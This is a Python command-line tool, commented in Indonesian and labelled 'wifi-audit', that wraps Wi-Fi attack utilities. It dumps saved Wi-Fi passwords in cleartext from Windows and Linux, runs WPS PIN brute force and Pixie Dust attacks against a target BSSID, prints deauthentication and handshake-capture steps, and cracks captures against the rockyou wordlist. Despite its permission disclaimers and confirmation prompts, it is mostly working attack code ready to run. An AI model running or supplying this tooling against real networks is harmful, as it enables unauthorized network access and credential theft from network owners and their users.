#!/usr/bin/env python3
"""
wifi-audit — toolkit terminal untuk audit Wi-Fi.

Mode pakai:
  1) saved      : baca password Wi-Fi yang tersimpan di perangkatmu (AMAN, selalu berhasil)
  2) scan       : daftar jaringan + jenis enkripsi
  3) check      : cek dependensi & dukungan monitor mode
  4) wps        : audit WPS PIN (butuh izin + adapter compatible)
  5) handshake  : tangkap WPA handshake untuk audit offline
  6) crack      : brute-force .cap dengan wordlist

Gunakan hanya pada jaringan yang kamu miliki atau punya izin eksplisit.
"""

import argparse
import os
import platform
import shutil
import subprocess
import sys
from pathlib import Path


# ─────────────────────────────────────────────────────────────
# Konstanta warna
# ─────────────────────────────────────────────────────────────
class C:
    G = "\033[92m"
    Y = "\033[93m"
    R = "\033[91m"
    B = "\033[94m"
    D = "\033[0m"


def info(msg):
    print(f"{C.B}[*]{C.D} {msg}")


def ok(msg):
    print(f"{C.G}[✓]{C.D} {msg}")


def warn(msg):
    print(f"{C.Y}[!]{C.D} {msg}")


def err(msg):
    print(f"{C.R}[x]{C.D} {msg}")


# ─────────────────────────────────────────────────────────────
# Utilitas
# ─────────────────────────────────────────────────────────────
def run(cmd, capture=True, check=False, timeout=300):
    """Jalankan command dengan error handling rapi."""
    if isinstance(cmd, str):
        cmd = cmd.split()
    try:
        return subprocess.run(
            cmd,
            capture_output=capture,
            text=True,
            check=check,
            timeout=timeout,
        )
    except FileNotFoundError:
        err(f"Tool tidak ditemukan: {cmd[0]}")
        return None
    except subprocess.CalledProcessError as e:
        err(f"Command gagal: {' '.join(cmd)}")
        if e.stderr:
            print(e.stderr.strip())
        return None
    except subprocess.TimeoutExpired:
        err("Timeout.")
        return None


def has(cmd) -> bool:
    return shutil.which(cmd) is not None


def require_root():
    if hasattr(os, "geteuid") and os.geteuid() != 0:
        err("Butuh root. Jalankan ulang dengan: sudo wifi-audit ...")
        sys.exit(1)


def confirm(prompt: str) -> bool:
    return input(f"{C.Y}{prompt}{C.D} [y/N]: ").strip().lower() == "y"


def banner():
    print(f"""
{C.B}╔══════════════════════════════════════════════════════════╗
║                  WIFI-AUDIT  v1.0                        ║
║     Terminal toolkit untuk audit Wi-Fi (jaringan berizin) ║
╚══════════════════════════════════════════════════════════╝{C.D}
""")


# ─────────────────────────────────────────────────────────────
# 1. SAVED — password Wi-Fi tersimpan di OS sendiri
# ─────────────────────────────────────────────────────────────
def cmd_saved(_args):
    system = platform.system()
    info(f"Sistem terdeteksi: {system}")

    if system == "Windows":
        r = run(["netsh", "wlan", "show", "profiles"])
        if not r:
            return
        profiles = []
        for line in r.stdout.splitlines():
            if "All User Profile" in line or "Semua Profil Pengguna" in line:
                profiles.append(line.split(":")[-1].strip())

        if not profiles:
            warn("Tidak ada profil Wi-Fi tersimpan.")
            return

        print(f"\n{'SSID':<30} {'PASSWORD'}")
        print("-" * 60)
        for ssid in profiles:
            p = run(["netsh", "wlan", "show", "profile", f"name={ssid}", "key=clear"])
            pw = "(tidak terbaca)"
            if p:
                for l in p.stdout.splitlines():
                    if "Key Content" in l or "Kunci Konten" in l:
                        pw = l.split(":")[-1].strip() or "(open/kosong)"
                        break
            print(f"{ssid:<30} {pw}")
        return

    if system == "Darwin":
        info("macOS: password di Keychain. Jalankan juga:")
        print('   security find-generic-password -wa "NAMA_WIFI"\n')
        r = run(["networksetup", "-listpreferredwirelessnetworks", "en0"])
        if r and r.stdout.strip():
            print(r.stdout)
        return

    # Linux
    if not has("nmcli"):
        err("Perlu nmcli. Install: sudo apt install network-manager")
        return

    r = run(["nmcli", "-t", "-f", "NAME,TYPE", "connection", "show"])
    if not r or not r.stdout.strip():
        err("Gagal membaca koneksi.")
        return

    wifi_names = []
    for line in r.stdout.strip().splitlines():
        parts = line.split(":")
        if len(parts) >= 2 and "wireless" in parts[1]:
            wifi_names.append(parts[0])

    if not wifi_names:
        for line in r.stdout.strip().splitlines():
            if "wireless" in line:
                wifi_names.append(line.split(":")[0])

    if not wifi_names:
        warn("Tidak ada koneksi Wi-Fi tersimpan.")
        return

    print(f"\n{'SSID':<30} {'PASSWORD'}")
    print("-" * 60)
    for name in wifi_names:
        p = run(["nmcli", "-s", "-g", "wifi-sec.psk", "connection", "show", name])
        pw = p.stdout.strip() if p and p.stdout else ""
        if not pw:
            pw = "(tidak terbaca — coba sudo)"
        print(f"{name:<30} {pw}")


# ─────────────────────────────────────────────────────────────
# 2. SCAN — daftar jaringan + enkripsi
# ─────────────────────────────────────────────────────────────
def cmd_scan(_args):
    if not has("nmcli"):
        err("Perlu nmcli. Install: sudo apt install network-manager")
        return

    info("Scanning jaringan...")
    r = run(["nmcli", "-t", "-f", "ACTIVE,SSID,BSSID,CHAN,SECURITY",
             "dev", "wifi", "--rescan", "yes"])
    if not r or not r.stdout.strip():
        err("Gagal scan. Pastikan Wi-Fi aktif.")
        return

    print(f"\n{'':2} {'SSID':<24} {'BSSID':<20} {'CH':<4} {'SECURITY'}")
    print("-" * 72)

    for line in r.stdout.strip().splitlines():
        parts = line.split(":")
        if len(parts) < 5:
            continue
        active = parts[0]
        sec = parts[-1]
        chan = parts[-2]
        bssid = parts[-3]
        ssid = ":".join(parts[1:-3])

        mark = f"{C.G}*{C.D}" if active == "yes" else " "
        if "WPA3" in sec or "SAE" in sec:
            sec_col = f"{C.R}{sec}{C.D}"
        elif "WPA" in sec:
            sec_col = f"{C.Y}{sec}{C.D}"
        else:
            sec_col = sec
        print(f"{mark}  {ssid:<24} {bssid:<20} {chan:<4} {sec_col}")

    print(f"\n{C.B}Catatan:{C.D}")
    print("  WPA/WPA2  → bisa diaudit offline (butuh handshake + wordlist)")
    print("  WPS       → bisa diaudit PIN (jika WPS aktif di router)")
    print(f"  {C.R}WPA3-SAE  → tidak bisa di-brute offline secara efektif{C.D}")


# ─────────────────────────────────────────────────────────────
# 3. CHECK — dependensi & hardware
# ─────────────────────────────────────────────────────────────
def cmd_check(_args):
    info("Cek dependensi:")
    tools = ["nmcli", "iw", "airodump-ng", "aireplay-ng",
             "aircrack-ng", "reaver", "wash", "bully"]
    for t in tools:
        if has(t):
            ok(t)
        else:
            warn(f"{t} (belum ada)")

    print(f"\n{C.B}[*] Interface Wi-Fi:{C.D}")
    r = run(["iw", "dev"])
    if r and r.stdout.strip():
        print(r.stdout.strip())
    else:
        warn("iw tidak tersedia / tidak ada interface.")

    print(f"\n{C.B}[*] Dukungan monitor mode:{C.D}")
    r = run(["iw", "list"])
    if r and r.stdout:
        if "monitor" in r.stdout.lower():
            ok("Kartu mendukung monitor mode (terdeteksi 'monitor')")
        else:
            warn("'monitor' tidak terdeteksi — kemungkinan tidak support")
    else:
        warn("Gagal menjalankan 'iw list'")


# ─────────────────────────────────────────────────────────────
# 4. WPS — audit WPS PIN
# ─────────────────────────────────────────────────────────────
def cmd_wps(args):
    require_root()

    tool = "reaver" if has("reaver") else ("bully" if has("bully") else None)
    if not tool:
        err("Perlu reaver/bully. Install: sudo apt install reaver")
        return

    info(f"Tool       : {tool}")
    info(f"Target     : {args.target}")
    info(f"Interface  : {args.interface}")
    if args.channel:
        info(f"Channel    : {args.channel}")
    info(f"Mode       : {'PIXIE DUST' if args.pixie else 'normal PIN brute'}")

    if not confirm("Lanjutkan audit WPS?"):
        warn("Dibatalkan.")
        return

    cmd = [tool, "-i", args.interface, "-b", args.target, "-vv"]

    if args.channel:
        cmd += ["-c", args.channel]

    if args.pixie:
        cmd += ["-S", "-p", "00000000"]

    if args.timeout:
        cmd += ["-t", str(args.timeout)]

    print()
    run(cmd, capture=False)


# ─────────────────────────────────────────────────────────────
# 5. HANDSHAKE — tangkap WPA handshake
# ─────────────────────────────────────────────────────────────
def cmd_handshake(args):
    require_root()

    if not has("airodump-ng"):
        err("Perlu aircrack-ng. Install: sudo apt install aircrack-ng")
        return

    mon = args.interface + "mon" if not args.interface.endswith("mon") else args.interface

    print(f"""
{C.B}Alur lengkap:{C.D}
  1. sudo airmon-ng start {args.interface}
  2. airodump-ng -c {args.channel} --bssid {args.target} -w {args.output} {mon}
  3. (terminal lain) sudo aireplay-ng -0 5 -a {args.target} -c <CLIENT_MAC> {mon}
  4. Tunggu baris {C.Y}WPA handshake{C.D} muncul di layar, lalu Ctrl+C
  5. wifi-audit crack --cap {args.output}-01.cap --wordlist rockyou.txt
""")

    if confirm("Jalankan airodump-ng sekarang?"):
        run(["airodump-ng", "-c", args.channel, "--bssid", args.target,
             "-w", args.output, mon], capture=False)


# ─────────────────────────────────────────────────────────────
# 6. CRACK — brute-force .cap dengan wordlist
# ─────────────────────────────────────────────────────────────
def cmd_crack(args):
    if not has("aircrack-ng"):
        err("Perlu aircrack-ng. Install: sudo apt install aircrack-ng")
        return

    cap = Path(args.cap)
    wl = Path(args.wordlist)

    if not cap.exists():
        err(f"File .cap tidak ditemukan: {cap}")
        return
    if not wl.exists():
        err(f"Wordlist tidak ditemukan: {wl}")
        print("   Dapatkan rockyou.txt: sudo apt install wordlists && gunzip /usr/share/wordlists/rockyou.txt.gz")
        return

    info(f"Capture  : {cap}")
    info(f"Wordlist : {wl}")
    info("Mulai brute-force... (tekan Ctrl+C untuk berhenti)\n")

    cmd = ["aircrack-ng", "-w", str(wl), str(cap)]
    if args.bssid:
        cmd += ["-b", args.bssid]

    run(cmd, capture=False)


# ─────────────────────────────────────────────────────────────
# MAIN
# ─────────────────────────────────────────────────────────────
def main():
    banner()

    p = argparse.ArgumentParser(
        prog="wifi-audit",
        description="Toolkit audit Wi-Fi — gunakan pada jaringan berizin.",
    )
    sub = p.add_subparsers(dest="cmd", required=True)

    sub.add_parser("saved", help="Baca password Wi-Fi tersimpan di OS sendiri")
    sub.add_parser("scan", help="Daftar jaringan + jenis enkripsi")
    sub.add_parser("check", help="Cek dependensi & hardware")

    w = sub.add_parser("wps", help="Audit WPS PIN")
    w.add_argument("--target", required=True, help="BSSID target (AA:BB:CC:DD:EE:FF)")
    w.add_argument("--interface", default="wlan0mon")
    w.add_argument("--channel", default="")
    w.add_argument("--pixie", action="store_true", help="Pixie Dust attack (lebih cepat)")
    w.add_argument("--timeout", type=int, default=0, help="Timeout per PIN (detik)")

    h = sub.add_parser("handshake", help="Tangkap WPA handshake")
    h.add_argument("--target", required=True, help="BSSID target")
    h.add_argument("--channel", required=True)
    h.add_argument("--interface", default="wlan0")
    h.add_argument("--output", default="capture")

    c = sub.add_parser("crack", help="Brute-force .cap dengan wordlist")
    c.add_argument("--cap", required=True)
    c.add_argument("--wordlist", required=True)
    c.add_argument("--bssid", default="")

    args = p.parse_args()

    handlers = {
        "saved": cmd_saved,
        "scan": cmd_scan,
        "check": cmd_check,
        "wps": cmd_wps,
        "handshake": cmd_handshake,
        "crack": cmd_crack,
    }
    handlers[args.cmd](args)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{C.Y}[!] Dibatalkan oleh user.{C.D}")
        sys.exit(0)
